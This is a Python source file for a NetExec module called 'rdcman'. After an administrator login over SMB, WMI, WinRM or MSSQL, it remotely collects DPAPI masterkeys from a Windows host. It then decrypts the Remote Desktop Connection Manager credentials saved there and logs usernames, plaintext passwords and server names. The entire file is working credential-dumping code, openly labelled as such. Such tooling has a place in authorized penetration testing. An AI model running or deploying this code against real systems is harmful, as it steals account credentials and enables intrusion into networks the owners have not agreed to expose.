from dploot.triage.rdg import RDGTriage, RDGServerProfile

from nxc.helpers.dpapi import decode_secret
from nxc.helpers.misc import CATEGORY


class NXCModule:
    name = "rdcman"
    description = "Remotely dump Remote Desktop Connection Manager (sysinternals) credentials"
    supported_protocols = ["smb", "wmi", "winrm", "mssql"]
    category = CATEGORY.CREDENTIAL_DUMPING

    def options(self, context, module_options):
        """ """

    def on_admin_login(self, context, connection):
        self.masterkeys = connection.dpapi_triage.collect_masterkeys_from_target(dump_users=True, dump_system=False)

        if len(self.masterkeys) == 0:
            context.log.fail("No masterkeys looted")
            return

        context.log.success("Looting RDCMan secrets")

        try:
            triage = RDGTriage(target=connection.dpapi_triage.target, conn=connection.dpapi_triage.conn, masterkeys=self.masterkeys)
            rdcman_files, rdgfiles = triage.triage_rdcman()
            for rdcman_file in rdcman_files + rdgfiles:
                if rdcman_file is None:
                    continue
                for rdg_cred in rdcman_file.rdg_creds:
                    log_text = f"{rdg_cred.username}:{decode_secret(rdg_cred.password)}"
                    if isinstance(rdg_cred, RDGServerProfile):
                        log_text = f"{rdg_cred.server_name} - {log_text}"
                    connection.dpapi_triage.log_secret(f"[{rdcman_file.winuser}][{rdg_cred.profile_name}] {log_text}", context.log)
        except Exception as e:
            context.log.debug(f"Could not loot RDCMan secrets: {e}")
